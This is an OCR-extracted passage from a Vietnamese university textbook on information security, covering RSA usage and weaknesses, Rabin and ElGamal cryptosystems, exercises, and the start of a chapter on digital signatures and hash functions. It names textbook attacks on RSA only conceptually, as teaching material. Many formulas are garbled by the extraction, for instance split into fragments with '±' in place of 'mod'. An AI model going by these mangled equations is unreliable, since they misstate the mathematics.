Để tiện cho việc giao dịch trên mạng có sử dụng truyền tin mật, người ta có thể thành lập các Public Directory (thư mục khoá công khai), lưu trữ các khoá công khai của các user. Thư mục này được đặt tại một điểm công cộng trên mạng sao cho ai cũng có thể truy nhập tới được để lấy khoá công khai của người cần liên lạc.
User (n,e)
Alice
Bob
Cathy
.
.
.
(85,23)
(117,5)
(4757,11)
.
.
.
3.3.3 Một số ứng dụng cơ bản (của các hệ thống mật mã khóa công khai nói chung)
a. Bảo mật trong truyền tin (Confidentiality)
A sẽ gửi cho B. B dễ dàng giải mã bằng khóa bí mật zB
b. Chứng thực
+ Alice ký lên tin cần gửi bằng cách mã hoá với khoá bí mật của cô ta và gửi cho Bob
+ Khi Bob muốn kiểm tra tính tin cậy của tin nhận được, anh ta chỉ việc tính và kiểm tra nếu X = X’ thì xác thực được tính tin cậy
(authenticity) của X.
Chú ý 1: Trong quá trình này cả việc kiểm tra (i) tính toàn vẹn của thông báo và việc (ii) xác thực danh tính của người gửi được thực hiện cùng một lúc. Ta có (i) là vì chỉ cần một bit của tin mà bị thay đổi thì sẽ lập tức bị phát hiện ngay do chữ ký không khớp. Ngoài ra có (ii) vì không ai có thể tạo ra được thông báo đó ngoài Alice, người duy nhất biết zA
.
Chú ý 2: Alice có thể ký vào giá trị băm (hash) của X thay vì ký thẳng lên X. Khi đó toàn bộ mã mà Alice sẽ chuyển cho Bob là . H là một hàm băm công khai.
143
2
12
)
( 13 ±
=
=
= Y
D
X
z
)
(X
E
B
Z
)
(X
D
A
z
))
(
,
(
)
,
( X
D
X
S
X
A
z
=
))
(
(
)
(
' X
D
E
X
E
X
A
A
A
z
Z
Z
=
=
)))
(
(
,
( X
H
D
X
A
z


**Bảng (nhận dạng tự động):**

| User | (n,e) |
|---|---|
| Alice Bob Cathy . . . | (85,23) (117,5) (4757,11) . . . |


![is-textbook trang 82](../assets/is-textbook/p0082.webp)


## Trang 83
<a id="p83"></a>

Cơ sở An toàn Thông tin – 2014
82 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Phương pháp này là hiệu quả hơn do tiết kiệm (hàm băm luôn cho ra một xâu độ dài cố định và thông thường ngắn hơn rất nhiều so với xâu đầu vào).
c. Kết hợp tính mật và tin cậy.
Chúng ta có thể làm như sau để kết hợp cả hai khả năng a và b như trên.
A gửi cho B
B phục hồi X như sau:
Để có bằng chứng nhằm đối phó với việc Alice có thể sau này phủ nhận đã gửi thông báo (non-repudiation) thì Bob phải lưu giữ
★
3.3.4 Một số vấn đề xung quanh thuật toán RSA
Vấn đề chọn p và q:
+ p và q phải là những số nguyên tố lớn, ít nhất là cỡ 100 chữ số.
+ p và q phải lớn cỡ xấp xỉ nhau ( về độ dài cùng 100 chữ số chẳng hạn).
Một vài con số về tốc độ thuật toán trong cài đặt:
So sánh với DES thì RSA:
+ Có tốc độ chậm hơn rất nhiều. Thường thì, RSA chậm ít nhất là 100 lần khi cài đặt bằng phần mềm, và có thể chậm hơn từ 1000 đến 10,000 lần khi cài đặt bằng phần cứng (còn tùy cách cài đặt)
+ Kích thước của khoá mật lớn hơn rất nhiều.
Nếu như p và q cần biểu diễn cỡ 300 bits thì n cần 600 bits. Phép nâng lên luỹ thừa là khá chậm so với n lớn, đặc biệt là nếu sử dụng phần mềm (chương trình).
Người ta thấy rằng thực hiện một phép nhân cỡ m + 7 nhịp Clock khi kích thước n là m bit.
Về bài toán phân tích ra thừa số nguyên tố
Giải thuật tốt nhất vẫn là phương pháp sàng số. Một ước lượng về thời gian thực hiện của giải thuật là:
L(n) ≈
Trong đó log2
n cho số biết số bit cần để biểu diễn n, số cần phân tích ra thừa số nguyên tố. Từ đó rút ra, nếu tăng n lên thêm 50 bit (quãng 15 chữ số thập phân) thì thời gian làm phân tích ra thừa số nguyên tố tăng lên 10 lần.
))
(
( X
D
E
Y
A
B
z
Z
=
))))
(
(
(
(
))
(
( X
D
E
D
E
Y
D
E
X
A
B
B
A
B
A
z
Z
z
Z
z
Z
=
=
)
(X
D
A
z
n
2
log
50
1
7
.
9
10
+


## Trang 84
<a id="p84"></a>

Cơ sở An toàn Thông tin – 2014
83 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Vào những năm cuối của thế kỷ 20, người ta đã ước lượng thấy, với n=200, L(n)
≈ 55 ngàn năm. Đối với khả năng thực hiện bằng xử lý song song, một trong các kết quả tốt nhất về phân tích TSNT với số lớn cho biết đã phân tích một số có 129 chữ số, phân bố tính toán trên toàn mạng Internet và mất trọn 3 tháng.
Như đã nêu, những số nguyên khó phân tích thừa số nhất là những hợp số là tích của 2 số nguyên tố có độ lớn xấp xỉ nhau (vì vậy các số nguyên tố p và q thường được chọn như vậy trong RSA). Từ điển Bách khoa mở, Wikipedia trên Internet, cho biết số nguyên có dạng như vậy lớn nhất cho đến nay mà được phân tích thừa số thành công, ký hiệu là RSA-768, có 768 bit hay 232 chữ số thập phân. Nó được phân tích thành công vào ngày 12/12/2009 nhờ sự cộng tác của nhiều cơ sở nghiên cứu hiện đại trong vòng 2 năm trời. Lượng tính toán thực hiện trên nguyên lý xử lý song song được so sánh tương đương với 2000 năm chạy liên tục của một cấu hình xử lý 2.2
GHz AMD Opteron
RSA-768 = 12301866845301177551304949583849627207728535695953347921973224521517264005
07263657518745202199786469389956474942774063845925192557326303453731548268
50791702612214291346167042921431160222124047927473779408066535141959745985
6902143413
RSA-768 = 33478071698956898786044169848212690817704794983713768568912431388982883793
878002287614711652531743087737814467999489
× 36746043666799590428244633799627952632279158164343087642676032283815739666
511279233373417143396810270092798736308917
Vấn đề đi tìm số nguyên tố lớn:
Một thuật toán để tạo ra tất cả các số nguyên tố là không tồn tại, tuy nhiên có những thuật toán khá hiệu quả để kiểm tra xem một số cho trước có phải là nguyên tố hay không (bài toán kiểm tra tính nguyên tố). Thực tế, việc tìm các số nguyên tố lớn cho RSA là một vòng lặp như sau:
1. Chọn một số ngẫu nhiên p nằm trong một khoảng có độ lớn yêu cầu (tính theo bit)
2. Kiểm tra tính nguyên tố của p, nếu là nguyên tố thì dừng lại, nếu không thì quay lại bước 1.


![is-textbook trang 84](../assets/is-textbook/p0084.webp)


## Trang 85
<a id="p85"></a>

Cơ sở An toàn Thông tin – 2014
84 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Những thuật toán tất định để kiểm tra tính nguyên tố là khá tốn thời gian và đòi hỏi được thực hiện trên máy tính có tốc độ cao. Tuy nhiên người ta cũng còn sử dụng các thuật toán xác suất, có khả năng „đoán‟ rất nhanh xem một số có phải nguyên tố không. Các thuật toán xác suất này không đưa ra quyết định đúng tuyệt đối, nhưng cũng gần như tuyệt đối; tức là xác suất báo sai có thể làm nhỏ tùy ý, chỉ phụ thuộc vào thời gian bỏ ra.
Xét ví dụ một thuật toán xác suất, dựa trên phương pháp sau đây của Lehmann.
Phương pháp Lehmann: Giả sử n là một số lẻ, với mỗi số nguyên a ta hãy ký hiệu:
G(a,n) =
Ví dụ: Với n=7, ta có 23=1, 33=6, 43=1, 53=6, 63=1; tức là G= {1,6}.
Theo Lehmann, nếu n là một số lẻ thì G(a,n)={1,n-1} với mọi a nguyên khi và chỉ khi n là số nguyên tố. Tuy nhiên với n hợp số, khả năng G(a,n)={1,n-1} vẫn xảy ra với xác suất 50% cho mỗi số nguyên a nguyên tố cùng nhau với n lựa chọn bất kỳ. Từ kết quả này, ta có phép thử như sau khi cần xác định tính nguyên tố của một số nguyên n:
1. Chọn ngẫu nhiên một số a ∈Zn
*
2. If (gcd(a,n) >1) return (“là hợp số”) else
3. return (“ có thể là nguyên tố”) else return (“là hợp số”)
Nếu như thực hiện phép thử này 100 lần và luôn thu được câu trả lời “có thể là nguyên tố” thì xác suất n không phải là số nguyên tố („đoán nhầm‟) sẽ chỉ là 2-100.
Để có thể tìm được số lớn với tính nguyên tố chắc chắn tuyệt đối, người ta có thể sử dụng phương pháp xác suất này để loại bỏ nhanh chóng các hợp số và chỉ thực hiện phép kiểm tra tất định cuối cùng với các số đã đáp ứng tốt ở phép thử.
Giải thuật tính luỹ thừa nhanh
Luỹ thừa có thể được tính như thông thường bằng phép nhân liên tục tuy nhiên tốc độ sẽ chậm. Luỹ thừa trong trường Zn
(modulo n) có thể tính nhanh hơn nhiều bằng giải thuật sau đây. Giải thuật này sử dụng hai phép tính là tính bình phương và nhân.
Để tính Xα (modul n):
1. Xác định các hệ số αi
trong khai triển của α trong hệ nhị phân:
α = α0
20 + α1
21 + α2
22 + ... + αk
2k
n
a
n
±
−
2
1
)
1
||
1
( 2
1
2
1
−
=
=
−
− n
n
a
a
If


## Trang 86
<a id="p86"></a>

Cơ sở An toàn Thông tin – 2014
85 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
2. Dùng vòng lặp k bước để tính k giá trị ± n, với i=1,k :
3. Từ bước 1, ta tính được Xα ± n bằng cách đem nhân với nhau các giá trị ± n đã tính ở bước 2 nếu như αi tương ứng của nó là 1:
Ví dụ 3.6: Xét RSA với n =179, e =73.
Với X= 2 ta có Y= 273 ± 179
73 = 64+8+1 = 26+23+20.
Y=264+8+1 = 264 × 28 × 21
★
3.3.5 Điểm yếu của giải thuật RSA
Trong hệ RSA, không phải tất cả các thông tin đều được che giấu tốt, tức là mọi khoá đều tốt và đều làm bản rõ thay đổi hoàn toàn.
Ví dụ 3.7: n = 35 = 5 x 7, m = 4 x 6
e = 5 (GCD (5,24) = 1)
X = 8
Y = Xe ± 35 = 8 = X!
Đối với bất kỳ khoá nào tồn tại ít nhất 9 bản rõ bị „phơi mặt‟, tuy nhiên đối với n
≥ 200 điều đó không còn quan trọng. Mặc dù vậy phải chú ý là nếu e không được chọn cẩn thận thì có thể gần đến 50% bản rõ bị lộ.
Ví dụ 3.8: Với n = 35, e = 17
{1, 6, 7, 8, 13, 14, 15, 20, 21, 27, 28, 29, 34} không che được i
X 2
1
1 2
2
2
2
2
4
2
...
−
−
×
=
×
=
×
=
k
k
k
X
X
X
X
X
X
X
X
X
i
X 2





=
=
=
1
,
0
,
1
)
(
2
2
i
i
i
i
i
X
X
α
α
α


## Trang 87
<a id="p87"></a>

Cơ sở An toàn Thông tin – 2014
86 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Người ta cho rằng có thể tránh được tình huống này nếu số nguyên tố được chọn là AN TOÀN. Một số nguyên tố được gọi là AN TOÀN nếu p=2p’+1 trong đó p’ cũng là số nguyên tố.
★
3.3.6 Đánh giá về an toàn của thuật toán RSA
Sự an toàn của thành phần khoá mật (private key) phụ thuộc vào tính khó của việc PTTSNT các số lớn.
Ký hiệu Z= (e,n) là khoá công khai.
Nếu biết PTTSNT của n là n=p×q thì sẽ tính được m=φ(n) =(p-1)(q-1). Do đó tính được d=e-1(mod m) theo thuật toán GCD mở rộng.
Tuy nhiên nếu không biết trước p,q thì như đã biết không có một thuật toán hiệu quả nào để PTTSNT đối với n, tức là tìm được p,q, khi n lớn. Nghĩa là không thể tìm được m và do đó không tính được d.
Chú ý: Độ an toàn của RSA chưa chắc hoàn toàn tương đương với tính khó của bài toán PTTSNT, tức là có thể tồn tại phép tấn công phá vỡ được RSA mà không cần phải biết PTTSNT của n, chẳng hạn nếu như có kẻ thành công trong các dạng tấn công sau:
1. Đi tìm thành phần khóa mật
Kẻ thù biết X và Y với Y=Dz
(X). Để tìm d nó phải giải phương trình:
X = Yd±n
Hay là tính d = logY
X
2. Đi tìm bản rõ:
Kẻ thù biết Y và e, để tìm được bản rõ X nó phải tìm cách tính căn thức bậc e theo đồng dư, để giải phương trình
Y=Xe
Một số dạng tấn công có điều kiện quan trọng
Đối với một số hệ cài đặt rơi vào một số điều kiện đặc biệt có thể trở nên kém an toàn với người sử dụng.
1. Common modulus attack: Khi một nhóm user sử dụng các khoá công khai Z=(e,n) khác nhau ở thành phần e nhưng giống nhau ở modul đồng dư n.
Khi đó, nếu kẻ thù tóm được hai đoạn bản mã mà:
+ của cùng một bản rõ được mã hoá bởi khoá PK khác nhau (từ hai user khác nhau)
+ hai thành phần e tương ứng là nguyên tố cùng nhau


## Trang 88
<a id="p88"></a>

Cơ sở An toàn Thông tin – 2014
87 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội thì nó sẽ có cách để giải được bản mã. Cụ thể là nếu kẻ thù biết e1
,e2
,n,Y1
,Y2
Vì (e1
,e2
)=1 nên nó có thể tìm được a và b sao cho:
a*e1
+b*e2
= 1
Suy ra kẻ thù có thể tìm được X từ:
Tóm lại nên tránh sử dụng chung modul đồng dư (common modulus) giữa những user cùng một nhóm làm việc nào đó.
2. Low exponent attack: Tấn công này xảy ra với điều kiện là giá trị e đã được chọn nhỏ (e mà nhỏ thì thuật toán mã hoá trong truyền tin mật cũng như kiểm định chữ ký sẽ nhanh hơn).
Nếu kẻ thù có thể tìm được e(e+1)/2 bản mã mà được mã hoá từ những bản rõ phụ thuộc tuyến tính thì hệ thống sẽ bị nguy hiểm. Tuy nhiên nếu các bản rõ này mà không có quan hệ với nhau thì không sao. Vì vậy nên ghép thêm vào các bản rõ những xâu nhị phân ngẫu nhiên để đảm bảo cho chúng là không bị phụ thuộc.
3. Low decryption attack:
Nếu thành phần khóa mật d mà đủ nhỏ thì có thể bị kẻ thù tìm thấy được
★
3.4 MỘT SỐ HỆ PKC KHÁC
3.4.1 Hệ Rabin
Hệ Rabin cũng xây dựng trên việc lấy n=p×q làm bí mật. N được coi là khoá công khai (PK) còn (p,q) là khoá bí mật (SK).
Mã hoá là việc thực hiện:
Y=X2 (mod n)
còn giải mã là việc tính căn bậc hai:
X= (mod n) (*)
Có thể thấy, nếu biết n=p×q thì dễ dàng tìm được nghiệm cho phương trình này, còn nếu không thì việc tìm nghiệm là khó tương đương với bài toán PTTSNT số n.
Y


## Trang 89
<a id="p89"></a>

Cơ sở An toàn Thông tin – 2014
88 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Khi biết N=p×q thì (*) được giải ra có bốn nghiệm2, do đó để xác định được đâu là bản rõ gốc phải có mẹo để chọn được đúng giá trị cần thiết trong số 4 nghiệm đó
Hệ Rabin có một số ưu điểm so với RSA:
- Tính an toàn được chứng minh hoàn toàn tương đương với bài toán PTTSNT, nói cách khác tính ATBM của Rabin là có thể chứng minh được (provable)
- Ngoại trừ trường hợp RSA hoạt động với e nhỏ còn thuật toán sinh mã của Rabin nhanh hơn nhiều so với RSA là hệ đòi hỏi phải tính luỹ thừa. Thời gian giải mã thì tương đương nhau
Nhược điểm: Vì phương trình giải mã cho 4 nghiệm nên làm khó dễ việc giải mã. Thông thường, bản rõ trước khi được mã hoá cần được nối thêm vào đuôi một chuỗi số xác định để làm dấu vết nhận dạng (chẳng hạn nối thêm 20 số 0 – như vậy trong số 4 nghiệm giải ra, chuỗi nào tận cùng bằng 20 con 0 thì đúng là bản rõ cần nhận). Vì lý do này nên Rabin thường được dùng chủ yếu cho chứng thực (chữ ký điện tử).
3.4.2 Hệ El-Gamal
Tạo khoá
Alice chọn một số nguyên tố p và hai số nguyên ngẫu nhiên g và u, cả hai đều nhỏ hơn p. Sau đó tính y =gu (mod p)
Bây giờ khóa công khai của Alice được lấy là (p,g,y), khoá mật là u.
Sinh mã
1. Nếu Bob muốn mã hoá một tin X để truyền cho Alice thì trước hết anh ta chọn một số ngẫu nhiên k sao cho (k,p-1) =1
2. Tính
a=gk (mod p)
b=ykX (mod p)
Mã là Y=(a,b) và có độ dài gấp đôi bản rõ.
Giải mã: Alice nhận được Y= (a,b) và giải ra X theo công thức sau:
(mod p)
2 Do phần này chỉ có mục đích giới thiệu tóm tắt nên ở đây không đi sâu hơn vào công thức tính nghiệm u a b
X =


## Trang 90
<a id="p90"></a>

Cơ sở An toàn Thông tin – 2014
89 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Ví dụ 3.9: p=11, g=3, u=6. Thế thì y=36=3 (mod 11). Khoá công khai là
(p,g,y)=(11,3,3) còn khoá bí mật là u=6.
Để mã hoá cho tin X=6, Bob chọn ngẫu nhiên k=7 và tính a=37=9(mod 11), b=37×6 = 10 (mod 11)
Mã là (a,b) = (9,10)
Bây giờ Alice nhận được (a,b) sẽ giải mã như sau
X = b/(au) = 10/(97) = 10 × 5 =6 (mod 11)


## Trang 91
<a id="p91"></a>

Cơ sở An toàn Thông tin – 2014
90 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Hãy lập luận chứng minh cụ thể là bài toán đóng thùng với một vector mang là siêu tăng sẽ luôn là dễ nếu có nghiệm
2. Chọn một số ngẫu nhiên M trong khoảng từ 5 đến 20. Thực hiện các công việc sau:
a) Bạn hãy xây dựng một vector siêu tăng có 5 thành phần trong đó có một thành phần có giá trị đúng bằng M của bạn và thành phần cuối cùng là 60. Hãy cho xem các phép tính để kiểm tra tính siêu tăng.
b) Dựa trên vector này bạn hãy xây dựng một hệ khoá công khai theo phương pháp của Merkle-Hellman (nguyên tắc từ bài toán đóng thùng). Hãy sử dụng thuật toán GCD mở rộng để tính giá trị nghịch đảo đồng dư.
c) Viết M của bạn dưới dạng nhị phân và gọi X là giá trị 5 bit cuối cùng. Bạn hãy sử dụng hệ khóa công khai vừa xây dựng ở trên để tính mã Y từ X.
d) Với giá trị Y tìm được ở câu trên, hãy cho biết cách giải mã để thu được tin X ban đầu.
3. Trong pha thiết lập tham số thuật toán RSA, tại sao ta phải chon 2 số nguyên tố p và q có độ lớn xấp xỉ nhau (cùng độ dài)?
4. Hãy hoàn thiện nốt một chứng minh tính đúng đắn của thuật toán GCD với phần bắt đầu như sau:
Chú ý rằng tại mỗi bước lặp thứ i ta có thể biểu diễn các giá trị hiện thời như sau
(chỉ số i viết trên là chỉ giá trị tại bước lặp thứ i)
Lấy đẳng thức trên trừ đi q lần đẳng thức dưới, trong đó q là thương số của phép chia giá trị hiện thời (vòng lặp i) của n1 và n2
, ta được:
( )
Chú ý rằng:
Từ đó sẽ suy ra: ( )
…
5. Cho p=11, q=17 trong hệ RSA. Chọn một số ngẫu nhiên M trong khoảng từ 5 đến
20. Hãy thực hiện các công việc sau:
a) Xây dựng khoá công khai và bí mật của hệ (chú ý áp dụng thuật toán GCD mở rộng).
b)Tính MÃ của tin M


## Trang 92
<a id="p92"></a>

Cơ sở An toàn Thông tin – 2014
91 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
c) Nếu sử dụng hệ này để làm chữ ký, xác định chữ ký cho M nói trên (chú ý dùng giải thuật nhạnh để tính lũy thừa đồng dư).
d)Nếu muốn gửi một thông báo M vừa có đảm bảo xác thực vừa có tính mật, cần thực hiện cụ thể thế nào?
6. Biết rằng hàm φ(n) có nhân tính, có nghĩa là φ(m*n) = φ(m) * φ(n) với mọi m và n nguyên mà gcd(m,n)=1. Hãy chứng minh rằng φ(n)= (p-1)* (q-1) khi n= p*q với p, q là số nguyên tố
7. Chứng tỏ rằng thuật toán RSA vẫn đúng, nghĩa là (Xe)d=X (mod n) ngay cả khi gcd(X,n)≠1


## Trang 93
<a id="p93"></a>

Cơ sở An toàn Thông tin – 2014
92 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương IV
CHỮ KÝ ĐIỆN TỬ VÀ HÀM BĂM
Chương này sẽ tiếp tục trình bày các công cụ cơ sở của KHMM, chữ ký điện tử và hàm băm, với các chủ đề chính như sau:
- Các khái niệm và nguyên lý thiết kế cơ sở
- Hàm băm và ứng dụng chữ ký điện tử
- Các kỹ thuật làm hàm băm
- Đọc thêm: Các hệ chữ ký khác RSA
- Đọc thêm: Các hệ DS đặc biệt
4.1 CÁC KHÁI NIỆM VÀ NGUYÊN LÝ THIẾT KẾ CƠ SỞ
Khái niệm chữ ký điện tử được hai nhà bác học Diffie và Hellman đề xuất trong cùng bài báo nổi tiếng của các ông khai sáng nguyên lý của hệ thống mật mã công khai
(1976). Ý tưởng về mô phỏng chữ ký tay trên văn bản trong đời thường đã có từ lâu, nhưng thực sự chỉ có thể thực hiện được cùng với sự ra đời của hệ mật mã KCK (khóa công khai). Như đã biết, hệ thống mật mã đối xứng đã được sử dụng phổ biến trước đó không có tính chất đại diện duy nhất cho một cá nhân. Trong khi đó, một hệ mã hóa khóa công khai (hay còn gọi là phi đối xứng) có thể được xem là được tạo lập để giúp bảo mật truyền tin trong liên lạc giữa 1 cá nhân và phần còn lại của xã hội. Nhờ có mật mã KCK, khái niệm chữ ký điện tử mới được hiện thực hóa và giúp cho giao dịch kinh tế thương mại trong đời sống có thể đi vào số hóa hoàn toàn, qua đó thúc đẩy hoạt động dịch vụ trực tuyến trên Internet phát triển như ngày này.
Chữ ký điện tử hay chữ ký số có thể so sánh tương tự hoàn toàn với chữ ký tay hay không? Thực ra không phải hoàn toàn tương tự. Chữ ký tay là dấu vết của con người tác động lên cùng bản giấy đã mang chứa văn bản (in/viết sẵn). Phần chữ ký tay và phần văn bản có sẵn là độc lập, không có quan hệ ràng buộc nào. Do các qui luật của thế giới vật lý, người ta không thể đánh tráo chữ ký theo kiểu đơn giản là xé bỏ phần tờ giấy chứa chữ ký và ghép nối vào một phần giấy mang chữ ký tạo mới khác.
Tuy nhiên trong thế giới số hóa, các qui luật vật lý này không có mặt, và bất cứ lập trình viên nào cũng có thể tha hồ cắt ghép văn bản số hóa mà không bị phát hiện.


## Trang 94
<a id="p94"></a>

Cơ sở An toàn Thông tin – 2014
93 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
4.1.1 Sơ đồ chữ ký cơ bản
Do đó, nguyên lý tạo chữ ký điện tử là khác hẳn và phức tạp hơn. Đó là, khi có một văn bản ở dạng nhị phân X, người ta phải tạo ra một chữ ký ở dạng nhị phân S sao cho S phụ thuộc hàm vào X, tức là S=f (X); hơn nữa quan hệ hàm này là bí mật (có tham số khóa bí mật) đối với người ngoài. Do đó nếu có kẻ nào thử đánh tráo (tức giả mạo) chữ ký, quan hệ hàm S=f (X) sẽ không còn đúng và bị phát hiện.
Tuy nhiên việc phát hiện xem một văn bản có chữ ký có là chuẩn hay bị giả mạo lại phải là một thao tác mà ai cũng làm được dễ dàng, không cần đến khóa bí mật kia
(do người chủ chữ ký nắm giữ). Vì vậy hệ thống chữ ký điện tử được xây dựng trên nguyên tắc sử dụng hai thuật toán riêng rẽ cho việc tạo chữ ký và kiểm định chữ ký, thông qua việc sử dụng cặp 2 hàm toán học đối lập nhau, một cần khóa bí mật còn một thì không. Chính do điều này, mật mã khóa công khai đã được khai thác để giúp hiện thực điểm chốt của cơ chế đặc biệt này.
Giả sử Alice đã thiết lập một hệ mật mã KCK với thành phần khóa bí mật zA và công khai ZA
, tức là có hàm sinh mã EZA
() và hàm giải mã DzA
(), khi đó Alice có thể
tạo chữ ký điện tử bằng hàm DzA
() và bất kỳ người nào khác sẽ kiểm tra bằng hàm
EZA
(). Cụ thể là, với văn bản nhị phân X, Alice sẽ tạo được chữ ký S= DzA
(X); văn bản
có chữ ký sẽ là Y=X||S. Khi văn bản này đến tay Bob, Bob sẽ kiểm tra tính hợp lệ bằng việc tính X‟= EZA
(S) và đối chiếu X = X‟? Lưu ký, Bob sẽ cần kiếm được khóa công khai của Alice, ZA
, bằng một cách nào đó.
Ví dụ 4.1 Giả sử Alice có một văn bản X = 0101 0011 0111. Giả sử Alice cũng đã thiết lập một hệ mật mã RSA với cặp khóa (eA
,dA
) theo modulo n. Alice có thể thiết
lập văn bản có chữ ký Y=X||Z như sau: X = 010 100 110 111 → S=XdA mod n =100
101 011 001 → Y=X|| S =010100110111100101011001
Khi Bob nhận được văn bản Y này, có thể kiểm định chữ ký thông qua:
- Tách Y thành hai phần X1
= 010100110111 và S1
= 100101011001
- Tính X2
= S1
eA mod n = 010100110111 rồi so sánh xem X1
⊕ X2
= 0? Nếu
đúng thì chữ ký hợp lệ
Lưu ý, dễ thấy trong Y phần chữ ký (S) và văn bản gốc (X) là có 2 xâu nhị phân có cùng chiều dài
4.1.2 Các ứng dụng của chữ ký điện tử
Tính chất không chối cãi được (non-repudiation):


## Trang 95
<a id="p95"></a>

Cơ sở An toàn Thông tin – 2014
94 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Như vậy nếu Bob đã nhận được văn bản có chữ ký X||S và dùng khóa công khai của Alice để kiểm định thành công, văn bản đó trở thành bằng chứng, ngay cả khi
Alice có muốn chối cãi đã tạo ra và ký nó cũng không được. Bởi vì chỉ duy nhất Alice mới sở hữu khóa dA bí mật để tạo ra được chữ ký hợp lệ mà thôi. Ta gọi tính chất này của chữ ký điện tử là tính không thể chối cãi được (non-repudiation). Ngay cả khi
Alice có khiếu nại bị oan với lý do chữ ký tạo ra bởi một kẻ đã ăn cắp được khóa bí mật của cô ta, thì điều này cũng không thể chứng minh được (tình trạng “tình ngay lý gian”).
Công chứng
Để có thể đảm bảo phòng tránh được tình trạng chữ ký giả mạo do kẻ gian ăn cắp được khóa bí mật của người bị hại, người ta đã giới thiệu thêm hệ thống công chứng – public notary. Ý tưởng thực hiện: có thêm một bên thứ ba tham gia, vô tư và có thẩm quyền hợp pháp, được gọi là công chứng viên (public notary), sẽ được thuê để ký xác nhận thêm vào sau chữ ký của Alice đối với những văn bản quan trọng mà
Alice ký. Văn bản đầy đủ chữ ký sẽ có dạng Y=X||SA
||SN
trong đó chữ ký của công
chứng viên SN
là ký trên văn bản X||SA
.
Bằng chứng biên nhận:
Trong truyền tin liên lạc, chữ ký điện tử có thể sử dụng để đảm bảo tính chính xác của tài liệu (bằng chữ ký của bên gửi A), và bên nhận B có thể gửi lại chữ ký của mình vào tài liệu đã nhận như là bằng chứng để A biết là B đã thực sự nhận được tài liệu đó. Nếu thủ tục này được thực hiện, sau này A có thể chứng minh được là mình đã gửi tài liệu cho B, ngay cả khi lúc đó B muốn chối cũng không được.
A→ B: Y= EZB
(X||DzA
(X))
B: tính EzB
(Y) thu được X và S=DzA
(X); kiểm tra xem X =? EZA
(S)
B → A: Y‟ = EZA
(DzB
(X))
A: tính SB
(X) = DzA
(Y‟), đó chính là chữ ký của B trên X, bằng chứng xác nhận B đã nhận được tài liệu X chính xác.
4.1.3 Nhược điểm của hệ chữ ký cơ sở
Hệ chữ ký điện tử theo tiếp cận ban đầu nói trên, tức là sử dụng Dz để ký và EZ để kiểm định, là khá đơn giản và phạm phải nhược điểm lớn:
- Chữ ký quá dài, dài đúng bằng tài liệu: Với văn bản dài, ta cần dùng việc chia khối rồi ký lên nhiều khối; cụ thể là X = X1
|| X2
|| X3
|| ... ||Xt
→ S= SA
(X1
) ||


## Trang 96
<a id="p96"></a>

Cơ sở An toàn Thông tin – 2014
95 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
SA
(X2
) || SA
(X3
) || ... || SA
(Xt
)). Rõ ràng số lượng khối trên văn bản đã ký nhiều gấp đôi ban đầu.
- Không những dài, việc thực hiện nhiều lần thuật toán KCK (ký lên từng khối) sẽ làm thủ tục ký có thể diễn ra rất lâu, thời gian tỷ lệ với độ dài văn bản. Điều này là không chấp nhận được với các giao dịch trực tuyến
- Kẻ tấn công có thể dễ dàng phá hệ thống chữ ký này bằng kiểu tấn công lắp ghép khối (thay đổi thứ tự, thêm hay bớt khối …). Cách làm chi tiết tương tự như trong tấn công vào chế độ mật mã bảng tra điện tử ECB, đã giới thiệu trong chương 2.
Vì vậy hệ thống chữ ký điện tử đơn giản kiểu này đã không được sử dụng. Giải pháp đầy đủ là có thêm sự hộ trợ của hàm băm, tức là “Băm” tài liệu trước khi ký, sẽ được trình bày tiếp theo đây.
4.2 HÀM BĂM VÀ ỨNG DỤNG CHỮ KÝ ĐIỆN TỬ
Một hàm băm H sẽ lấy ở đầu vào một thông tin X có kích thước bất kỳ và sinh kết quả ra là một chuỗi hX
=h(X) có độ dài cố định, thường là nhỏ hơn nhiều so với kích thước của X. Chuỗi này thường được gọi là cốt yếu, hay cốt (digest) của thông tin X.
Ví dụ: Thông tin X có thể là một tệp độ dài hàng trăm Kb trong khi cốt của nó chỉ là một khối có độ dài 128bit. Tất nhiên, điều đó dẫn đến khả năng có thể có 2 thông tin X≠X‟ mà cho cùng một cốt giống nhau với một hàm băm, tức là H(X)=h(X‟).
Trường hợp này gọi là đụng độ (collision).
Ví du: Hàm H(X) được lấy là hàm lấy số dư phép chia cho 10, rõ ràng ta có:
H(56)= H(156) = H(96) ...
Tuy nhiên với hàm băm thiết kế tốt, đụng độ là gần như không thể xảy ra được trên thực tế. Nói cách khác nếu cố đi tìm, khối lượng tính toán phải thực hiện là rất lớn, không khả thi với công cụ tính toán hiện thời.
Hàm băm có ứng dụng chủ chốt trong các hệ chữ ký điện tử được sử dụng hiên nay. Thay vì ký (tức là thực hiện thuật toán DzA
) lên văn bản X, Alice cần thực hiện
việc ký lên hX
; như vậy văn bản đã ký sẽ có dạng X|| DzA
(H(X)).
Để đảm bảm an toàn cao, chống được tấn công giả mạo chữ ký, chúng ta cần sử dụng các hàm băm mật mã (cryptographic hash function) với các thuộc tính như sau:
1. Lấy đầu vào là một xâu với độ dài bất kỳ và sinh ra một xâu với độ dài cố định.
2. Có tính một chiều (one - way): biết X, có thể dễ dàng tính được giá trị băm hX
,
nhưng không thể tính ngược được X khi chỉ biết hX
, với công cụ tính toán hiện
nay (bất khả thi về tính toán)


## Trang 97
<a id="p97"></a>

Cơ sở An toàn Thông tin – 2014
96 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3. Có tính phi đụng độ cao (collision free), tức là thực tế không thể tim được hai thông tin X ≠X‟ sao cho . Tất nhiên, đây là bất khả thi về mặt tính toán .
Nhận xét:
1. Các thuộc tính trên của hàm băm là cần thiết cho hệ chữ ký điện tử (DS), vì:
